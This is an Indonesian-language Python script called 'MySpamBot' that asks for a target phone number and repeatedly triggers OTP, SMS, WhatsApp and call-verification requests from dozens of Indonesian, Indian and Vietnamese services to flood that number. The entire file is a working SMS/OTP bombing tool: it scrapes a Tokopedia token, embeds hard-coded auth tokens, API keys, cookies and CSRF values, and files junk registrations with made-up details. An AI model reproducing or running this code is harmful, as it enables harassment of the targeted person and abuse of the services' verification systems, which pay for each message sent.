import sys
import subprocess
import time
import random
import os
import urllib3
import json
import re

try:
    import requests
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", 'requests'])
    import requests

# Inisialisasi Variasi Warna Output Terminal.
hijau   = "\033[1;92m"
putih   = "\033[1;97m"
abu     = "\033[1;90m"
kuning  = "\033[1;93m"
ungu    = "\033[1;95m"
merah   = "\033[1;91m"
biru    = "\033[1;96m"

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def autoketik(s):
    for c in s + "\n":
        sys.stdout.write(c)
        sys.stdout.flush()
        time.sleep(0.02)

def countdown(time_sec):
    while time_sec > 0:
        mins, secs = divmod(time_sec, 60)
        timeformat = '\033[1;97m[\033[1;93m•\033[1;97m] Silakan Menunggu Dalam Waktu \033[1;92m{:02d}:{:02d}'.format(mins, secs)
        waktu = time.localtime()
        keterangan_jam = time.strftime("%H:%M:%S", waktu)
        print(f"{timeformat} | {kuning}Waktu {keterangan_jam}", end='\r')
        time.sleep(1)
        time_sec -= 1
    print(" " * 80, end='\r')

def tanya(nomor):
    while True:            
        a = input(f"""{merah}Apakah Anda ingin mengulangi Spam Tools? y/t 
{putih}Input Anda: {hijau}""")
        if a.lower() == "y":
            start(nomor, 1)
            break
        elif a.lower() == "t":
            autoketik(f"{hijau}Berhasil Keluar Dari Tools")
            sys.exit()
            break
        else:
            print("Masukkan Pilihan Dengan Benar")

def jam(nomor): 
    autoketik("Program Berjalan!")
    b = nomor[1:12]
    c = "62" + b
    
    for _ in range(10): 
        print(f"\n{putih}[*] Mengirim Requests Siklus Ke-{_}...")
        
        # --- DAFTAR API DARI KODE ASLI KAMU ---

        try:
            # Tokopedia (Butuh scraping token)
            r_tokped = requests.get('https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn='+nomor+'&ld=https%3A%2F%2Faccounts.tokopedia.com%2Fregister%3Ftype%3Dphone%26phone%3D{}%26status%3DeyJrIjp0cnVlLCJtIjp0cnVlLCJzIjpmYWxzZSwiYm90IjpmYWxzZSwiZ2MiOmZhbHNlfQ%253D%253D', headers={'User-Agent': "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36"}, timeout=5)
            tk = re.search(r'\<input\ id=\"Token\"\ value=\"(.*?)\"\ type\=\"hidden\"\>', r_tokped.text)
            if tk:
                requests.post('https://accounts.tokopedia.com/otp/c/ajax/request-wa', headers={'User-Agent': "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36",'Content-Type' : 'application/x-www-form-urlencoded; charset=UTF-8'}, data={"otp_type" : "116","msisdn" : nomor,"tk" : tk.group(1),"email" : '',"original_param" : "","user_id" : "","signature" : "","number_otp_digit" : "6"}, timeout=5)
        except Exception: pass

        try:
            # Thai_friendly
            requests.post("https://www.thaifriendly.com/pl/index.php",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36'},data={'z':'phonelogingetpin','country':'62','number':b,'ppclienttoken':'igq39qdc9rwk2ax1zrgdq'}, timeout=5)
        except Exception: pass

        try:
            # Klikdoc
            requests.post("https://nuubi.herokuapp.com/api/spam/klikdok", data={'number':nomor}, timeout=5)
        except Exception: pass

        try:
            # RupiahCepat Auth Code
            requests.post('https://apiservice.rupiahcepatweb.com/webapi/v1/request_login_register_auth_code',headers={"accept": "text/html, application/xhtml+xml, application/json, */*","content-type": "application/x-www-form-urlencoded; charset=UTF-8","origin": "https://h5.rupiahcepatweb.com","user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.132 Safari/537.36"},data={"data":json.dumps({"mobile":nomor,"noise":"1583590641573155574","request_time":"158359064157312","access_token":"11111"})}, timeout=5)
        except Exception: pass

        try:
            # Ktbs
            requests.get(f'https://core.ktbs.io/v2/user/registration/otp/{nomor}', timeout=5)
        except Exception: pass

        try:
            # Klikwa
            requests.post("https://api.klikwa.net/v1/number/sendotp",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36','Authorization':'Basic QjMzOkZSMzM='},data=json.dumps({"number":"+62"+b}), timeout=5)
        except Exception: pass

        try:
            # Payfazz Trimegah
            requests.post('https://sbn.trimegah.id/agent/register/sendOtp',data={ 'noHp':nomor,'email':'yvtix@zx.id' }, timeout=5)
        except Exception: pass

        try:
            # Rupa-rupa
            requests.post("https://wapi.ruparupa.com/auth/generate-otp",headers={"authorization":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1dWlkIjoiYTQyNDMyZDctZjI5NS00Zjk0LTllYTYtZjlkZmM0ZDgwY2RiIiwiaWF0IjoxNjU3MTI0OTQwLCJpc3MiOiJ3YXBpLnJ1cGFydXBhIn0.4j37JW_U6DVynJ0wCxHmVNI8SbpsaeUgqk3SEihJmvs","content-type":"application/json","x-company-name":"odi","accept":"application/json"},data=json.dumps({"phone":"0"+nomor,"action":"register","channel":"message","email":"","token":"","customer_id":"0","is_resend":0}), timeout=5)
        except Exception: pass

        try:
            # Payfazz
            requests.post("https://api.payfazz.com/v2/phoneVerifications",data={"phone":"0"+nomor},headers={"accept": "*/*", "origin": "https://www.payfazz.com","user-agent": "Mozilla/5.0 (Linux; Android 5.1.1; SM-G600S Build/LMY47V; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/59.0.3071.125 Mobile Safari/537.36", "content-type": "application/x-www-form-urlencoded; charset=UTF-8"}, timeout=5)
        except Exception: pass
        
        try:
            # Tri
            requests.post('https://registrasi.tri.co.id/daftar/generateOTP?',data = {'msisdn':nomor}, timeout=5)
        except Exception: pass

        try:
            # Redbus
            requests.get('https://m.redbus.id/api/getOtp?number='+nomor+'&cc=62&whatsAppOpted=True',headers={"user-agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.132 Mobile Safari/537.36"}, timeout=5)
        except Exception: pass

        try:
            # DuniaGames
            requests.post('https://api.duniagames.co.id/api/transaction/v1/top-up/transaction/req-otp/',headers={'accept':'application/json, text/plain, */*','content-type':'application/json','origin':'https://duniagames.co.id'},json={"phoneNumber":("0"+b),"inquiryId":"219424679"}, timeout=5)
        except Exception: pass

        try:
            # Alodoc
            requests.post("https://nuubi.herokuapp.com/api/spam/alodok", data={"number":nomor}, timeout=5)
        except Exception: pass

        try:
            # Justdial
            requests.post(f"https://t.justdial.com/api/india_api_write/10aug2016/sendvcode.php?mobile={nomor}", headers={'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.11 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.11'}, timeout=5)
        except Exception: pass

        try:
            # SecuredAPI
            requests.post(f"https://securedapi.confirmtkt.com/api/platform/register?mobileNumber={nomor}", headers={'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.11 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.11','Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'}, timeout=5)
        except Exception: pass

        try:
            # Matahari
            requests.post("https://www.matahari.com/rest/V1/thorCustomers/registration-resend-otp",headers={"user-agent":"Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36","content-type":"application/json","accept":"*/*"},data=json.dumps({"otp_request":{"mobile_number":nomor,"mobile_country_code":"+62"}}), timeout=5)
        except Exception: pass

        try:
            # MPL
            requests.post('https://global-api.mpl.live/auth/init/otp', headers={'language': 'in','user-agent': 'mpl-android/1000153 (RV-153)','content-type': 'application/json; charset=utf-8'}, data='{"countryCode":62,"mobileNumber":"' + b + '","referrerCode":"","signUpOfferCode":"","imei":{"imei1":"","imei2":""},"gameId":1000002,"ivbb":"","userUid":"a0861be9-9c71-44ae-b9a2-6a63b8edba48"}', timeout=5)
        except Exception: pass

        try:
            # Bocil
            requests.post("https://bocil.id/mobile/v1/miscallotp_request.php",headers={'user-agent':'okhttp/3.10.0'},data={'user_id':'','language':'in','phone':'62'+b,'device_id':'590bc36d99d6dddb','retry':'0'}, timeout=5)
        except Exception: pass

        try:
            # Battlefront
            requests.post("https://battlefront.danacepat.com/v1/auth/common/phone/send-code",headers={'user-agent':'Android/9;vivo/vivo 1902;KtaKilat/3.7.5;Device/;Android_ID/590bc36d99d6dddb;Channel/google_play;Ga_ID/bce68810-4f8a-4675-9452-e0d8565c9a50'},data={'mobile_no':b}, timeout=5)
        except Exception: pass

        try:
            # Omamoriexpress
            requests.post("https://omamoriexpress.isellershop.com/services/identity/requestOTP",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36'},data={'destination':'0'+b,'otpLength':'6'}, timeout=5)
        except Exception: pass

        try:
            # Danafix
            requests.post("https://api.danafix.id/mob/client/verification/send",headers={'user-agent':'okhttp/4.2.0'},data='{"client_id":"0%s","guid":"dcd0b4e8-c9f7-4fe2-b66b-5e022a14acb8","type":"new","otp_via_zalo":false}'%b, timeout=5)
        except Exception: pass

        try:
            # Pinjamindo
            requests.get("https://appapi.pinjamindo.co.id/api/v1/custom/send_verify_code?mobile=62%s&af_id=1603255661130-6766273395770306663&app=pinjamindo&b=vivo&c=GooglePlay&gaid=bce68810-4f8a-4675-9452-e0d8565c9a50&instance_id=eEARw8yXQImtIANt3oU0zh&is_root=0&l=in&m=vivo+1902&os=android&r=9&sdk=28&simulator=0&t=1432349188&v=10011&sign=46565D573B5BB08099A60A3414F265550092E215"%b, timeout=5)
        except Exception: pass

        try:
            # Jumpstart
            requests.post("https://api.jumpstart.id/graphql",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36','content-type':'application/json'},data=json.dumps({"operationName":"CheckPhoneNoAndGenerateOtpIfNotExist","variables":{"phoneNo":"+62"+b},"query":"query CheckPhoneNoAndGenerateOtpIfNotExist($phoneNo: String!) {\n  checkPhoneNoAndGenerateOtpIfNotExist(phoneNo: $phoneNo)\n}\n"}), timeout=5)
        except Exception: pass

        try:
            # Asani
            requests.post("https://api.asani.co.id/api/v1/send-otp",headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36'},data=json.dumps({"phone":"62"+b,"email":"akuntesnuyul@gmail.com"}), timeout=5)
        except Exception: pass

        try:
            # Nutriclub
            requests.post("https://www.nutriclub.co.id/otp/?phone=0"+b+"&old_phone=0"+b,headers={'user-agent':'Mozilla/5.0 (Linux; Android 9; vivo 1902) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.136 Mobile Safari/537.36'}, timeout=5)
        except Exception: pass

        try:
            # Depop
            requests.put("https://webapi.depop.com/api/auth/v1/verify/phone", data=json.dumps({"phone_number":nomor,"country_code":"ID"}), headers={"accept": "application/json, text/plain, */*","User-Agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.101 Mobile Safari/537.36","Content-Type": "application/json"}, timeout=5)
        except Exception: pass

        try:
            # Sooplai
            requests.post("https://api.sooplai.com/customer/register/otp/request", data=json.dumps({"phone":nomor}), headers={"accept": "application/json, text/plain, */*","User-Agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36","Content-Type": "application/json","origin": "https://www.sooplai.com"}, timeout=5)
        except Exception: pass

        try:
            # Jagreward
            requests.get("https://id.jagreward.com/member/verify-mobile/"+b+"/", headers={"X-Requested-With": "XMLHttpRequest","User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.162 Mobile Safari/537.36","Origin": "https://id.jagreward.com"}, timeout=5)
        except Exception: pass

        try:
            # Sampingan
            requests.post("https://srv3.sampingan.co.id/auth/generate-otp", data=json.dumps({"countryCode":"+62","phoneNumber":b}), headers={"Content-Type": "application/json","User-Agent": "okhttp/4.4.0"}, timeout=5)
        except Exception: pass

        try:
            # KlikIndomaret
            requests.get("https://account-api-v1.klikindomaret.com/api/PreRegistration/SendOTPSMS?NoHP="+nomor, headers={"user-agent": "Mozilla/5.0 (Linux; Android 10; SM-A107F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36","accept": "*/*"}, timeout=5)
        except Exception: pass

        try:
            # Qtva
            requests.post("https://qtva.id/page/frames.php?f=eVBDUVU0NE1DTStQTmgvallDaTA0QT09&p=RUtYZFBydUdXTmVWMUtnc3M1ZmtnVFpMSXRxTWlvQUduaTR6VFZzRk00UT0=&hc=bmFSencyM2FmUWxmckV4Y0pXdEVOQ1pYZW5pY0pXSlBENHZSaCtJNmtTSnR0SHJWeEJaOUhWZHVSUHpRcXhWTg==", data={"namaDepan":"Tahalu"+str(random.randrange(11,99)),"emailNomor":"random@mail.com","password":"Indo"+str(random.randrange(111,999)),"konfirmasiPass":"Indo"+str(random.randrange(111,999))}, timeout=5)
        except Exception: pass

        try:
            # Matchwatch (Jamtangan)
            requests.post('https://apiv2.jamtangan.com/validateuniqueid', files={'params':(None, nomor),'step':(None, '2'),'type':(None, 'sms')}, timeout=5)
        except Exception: pass

        try:
            # Tokomanamana
            requests.post('https://tokomanamana.com/ma/auth/request_token_merchant/',data={'phone':nomor},headers={'Accept': '*/*','Origin': 'https://tokomanamana.com','X-Requested-With': 'XMLHttpRequest','Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, timeout=5)
        except Exception: pass

        try:
            # Harnic
            requests.post('https://harnic.id:443/login/phone_auth_OTP', data={'phone':nomor}, timeout=5)
        except Exception: pass
        
        try:
            # Sayurbox
            requests.post("https://www.sayurbox.com/graphql/v1?deduplicate=1",headers={"authorization":"eyJhbGciOiJSUzI1NiIsImtpZCI6ImY4NDY2MjEyMTQxMjQ4NzUxOWJiZjhlYWQ4ZGZiYjM3ODYwMjk5ZDciLCJ0eXAiOiJKV1QifQ.eyJhbm9ueW1vdXMiOnRydWUsImF1ZCI6InNheXVyYm94LWF1ZGllbmNlIiwiYXV0aF90aW1lIjoxNjYyNjQwMTA4LCJleHAiOjE2NjUyMzIxMDgsImlhdCI6MTY2MjY0MDEwOCwiaXNzIjoiaHR0cHM6Ly93d3cuc2F5dXJib3guY29tIiwibWV0YWRhdGEiOnsiZGV2aWNlX2luZm8iOm51bGx9LCJuYW1lIjpudWxsLCJwaWN0dXJlIjpudWxsLCJwcm92aWRlcl9pZCI6ImFub255bW91cyIsInNpZCI6ImIwYjc1ZjI1LTllZmYtNDJjNS1hNmJiLWMyYjA3ZGI2YjVkOSIsInN1YiI6IllsNzB5YmtVWFl1dmstU3BTbkQ0ODlWX3NGOTIiLCJ1c2VyX2lkIjoiWWw3MHlia1VYWXV2ay1TcFNuRDQ4OVZfc0Y5MiJ9.DCYJRFjl-TTezyjXba-XLOOUK2ppvNBL--ETojGa_UauO0zyaaD090eFaMpglVThj-y3fbFany9eT1qx5y1olulqTGxExI1DsIVN8_Ds6cQuTPaYsBKFwgHZQSnKRkRAP3aEILhzRMsUUG7kwBJWCziTC9nGfBWl7tPwHoYmnerOzsSnTUjCnOfDphMuj_glxHsKDPtIUwie2xi00d0NhMDnc2kyrkJc8xer7XLXWJGzZVvI-3wl72VLcB1GmDVZKo-JX9tAhzO7lsGSXm9G0lSYKD_NUUMKbU7d4w_2Col3Lhu6E0ltyw4nmna8ssc0q8_ti1b9F-HL1GfRzTRa-g","content-type":"application/json","accept":"*/*","origin":"https://www.sayurbox.com"},data=json.dumps({"operationName":"generateOTP","variables":{"destinationType":"whatsapp","identity":"+62"+nomor},"query":"mutation generateOTP($destinationType: String!, $identity: String!) {\n  generateOTP(destinationType: $destinationType, identity: $identity) {\n    id\n    __typename\n  }\n}"}), timeout=5)
        except Exception: pass

        try:
            # Tokko
            requests.post("https://api.tokko.io/graphql",headers={"accept-language":"id","user-agent":"Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36","x-tokko-api-client":"merchant_web","content-type":"application/json","accept":"*/*","origin":"https://web.lummoshop.com"},data=json.dumps({"operationName":"generateOTP","variables":{"generateOtpInput":{"phoneNumber":"+62"+nomor,"hashCode":"","channel":"WHATSAPP","userType":"MERCHANT"}},"query":"mutation generateOTP($generateOtpInput: GenerateOtpInput!) {\n  generateOtp(generateOtpInput: $generateOtpInput) {\n    phoneNumber\n  }\n}\n"}), timeout=5)
        except Exception: pass

        try:
            # Carsome
            requests.post("https://www.carsome.id/website/login/sendSMS",headers={"x-language":"id","user-agent":"Mozilla/5.0 (Linux; Android 9; Redmi 6A) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Mobile Safari/537.36","content-type":"application/json","accept":"application/json, text/plain, */*","country":"ID"},data=json.dumps({"username":nomor,"optType":1}), timeout=5)
        except Exception: pass

        try:
            # Jenius
            requests.post("https://api.btpn.com/jenius", json.dumps({"query": "mutation registerPhone($phone: String!,$language: Language!) {\n  registerPhone(input: {phone: $phone,language: $language}) {\n    authId\n    tokenId\n    __typename\n  }\n}\n","variables": {"phone":"+62"+nomor,"language": "id"},"operationName": "registerPhone"}),headers={"btpn-apikey": "f73eb34d-5bf3-42c5-b76e-271448c2e87d","version": "2.36.1-7565","Content-Type": "application/json","Cookie": "c6bc80518877dd97cd71fa6f90ea6a0a=24058b87eb5dac1ac1744de9babd1607"}, timeout=5)
        except Exception: pass

        try:
            # Alodokter
            requests.post('https://www.alodokter.com/login-with-phone-number', headers={'x-csrf-token': 'UG8hv2kV0R2CatKLXYPzT1isPZuGHVJi8sjnubFFdU1YvsHKrmIyRz6itHgNYuuBbbgSsCmfJWktrsfSC9SaGA==','user-agent': 'Mozilla/5.0 (Linux; Android 11; vivo 2007) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.45 Mobile Safari/537.36','content-type': 'application/json','accept': 'application/json','origin': 'https://www.alodokter.com'},data=json.dumps({"user": {"phone": "0"+nomor}}), timeout=5)
        except Exception: pass

        try:
            # Pizzahut
            requests.post('https://api-prod.pizzahut.co.id/customer/v1/customer/register', headers={'x-device-type': 'PC','x-platform': 'WEBMOBILE','x-channel': '2','content-type': 'application/json;charset=UTF-8','accept': 'application/json','x-client-id': 'b39773b0-435b-4f41-80e9-163eef20e0ab','origin': 'https://www.pizzahut.co.id'},data=json.dumps({  "email": "aldigg088@gmail.com",  "first_name": "Xenzi",  "last_name": "Wokwokw",  "password": "Aldi++\\/67",  "phone": "0"+nomor,  "birthday": "2000-01-02"}), timeout=5)
        except Exception: pass

        try:
            # Kredinesia
            requests.post("https://api.kredinesia.id/v1/login/verificationCode",headers={"accept":"application/json, text/plain, */*","user-agent":"Mozilla/5.0 (Linux; Android 10; M2006C3LG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/87.0.4280.101 Mobile Safari/537.36","content-type":"application/json;charset=UTF-8","origin":"https://www.kredinesia.id"},data=json.dumps({"phone":nomor,"captcha":""}), timeout=5)
        except Exception: pass

        try:
            # Ginee
            requests.post("https://accounts.ginee.com/api/iam-service/account/send-verification-code",headers={"Accept":"application/json, text/plain, */*","Content-Type":"application/json;charset=UTF-8","Origin":"https://accounts.ginee.com"},data=json.dumps({"account":"0"+nomor,"countryCode":"ID","verificationPurpose":"USER_REGISTRATION","verificationType":"PHONE"}), timeout=5)
        except Exception: pass

        try:
            # Misteraladin
            requests.post("https://m.misteraladin.com/api/members/v2/otp/request",headers={"content-type":"application/json","accept":"application/json, text/plain, */*","user-agent":"Mozilla/5.0 (Linux; Android 11; CPH2325) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.4606.85 Mobile Safari/537.36","origin":"https://m.misteraladin.com"},data=json.dumps({"phone_number_country_code":"62","phone_number":nomor,"type":"register"}), timeout=5)
        except Exception: pass
        
        # --- API ALTERNATIF (dari except ConnectionError) ---
        
        try:
            # Grabtaxi
            requests.post('https://p.grabtaxi.com/api/passenger/v2/profiles/register', data={'phoneNumber':nomor, 'countryCode': 'ID', 'name': 'nuubi', 'email': 'nuubi@mail.com', 'deviceToken': '*'}, headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.117 Safari/537.36'}, timeout=5)
        except Exception: pass
        
        try:
            # Grab
            requests.post('https://api.grab.com/grabid/v1/phone/otp',data={'method':'CALL','countryCode':'id','phoneNumber':nomor,'templateID':'pax_android_production'}, timeout=5)
        except Exception: pass

        try:
            # Grabfood
            requests.post(f'https://api-sms-v2.herokuapp.com/grab-food?phone={nomor}', timeout=5)
        except Exception: pass

        try:
            # Nhaphang
            requests.post(f'https://api-sms-v2.herokuapp.com/nhap-hang-247?phone={nomor}', timeout=5)
        except Exception: pass

        try:
            # Elines
            requests.post(f'https://api-sms-v2.herokuapp.com/elines?phone={nomor}', timeout=5)
        except Exception: pass

        try:
            # Metavn
            requests.post(f'https://api-sms-v2.herokuapp.com/meta-vn?phone={nomor}', timeout=5)
        except Exception: pass

        try:
            # Bachhoaxanh
            requests.post(f'https://api-sms-v2.herokuapp.com/bach-hoa-xanh?phone={nomor}', timeout=5)
        except Exception: pass

        try:
            # Tiki
            requests.post(f'https://api-sms-v2.herokuapp.com/tiki?phone={nomor}', timeout=5)
        except Exception: pass

        try:
            # Gojoy
            requests.post(f'https://api-sms-v2.herokuapp.com/gojoy?phone={nomor}', timeout=5)
        except Exception: pass

        try:
            # Vntrip
            requests.post(f'https://api-sms-v2.herokuapp.com/vntrip?phone={nomor}', timeout=5)
        except Exception: pass

        try:
            # Thegioididong
            requests.post(f'https://api-sms-v2.herokuapp.com/the-gioi-di-dong?phone={nomor}', timeout=5)
        except Exception: pass

        # --- SELESAI ---
        
        print(f"\n{hijau}[+] Siklus Spam Ke-{_} Selesai.")
        countdown(120)

def start(nomor, is_repeat=0):
    if is_repeat == 0:
        clear_screen()
        print(f"""
{putih}Selamat datang di {hijau}MySpamBot
{putih}Author    : {kuning}Ricky Khairul Faza
{putih}Github    : {biru}github.com/rickyfazaa
{putih}Instagram : {biru}instagram.com/rickyfazaa
        """)
        nomor = input(f"{putih}Masukkan Nomor Target: {hijau}")
        if nomor.startswith("0"):
            nomor = nomor[1:] 
            
    print(f"{putih}Infinite Loop Spam to {merah}{nomor} {putih}is Ready!")
    jam(nomor)
    tanya(nomor)

def main():
    clear_screen()
    try:
        start("", 0)
    except KeyboardInterrupt:
        print(f"\n\n{merah}[!] Program dihentikan oleh pengguna.")
        sys.exit()

if __name__ == "__main__":
    main()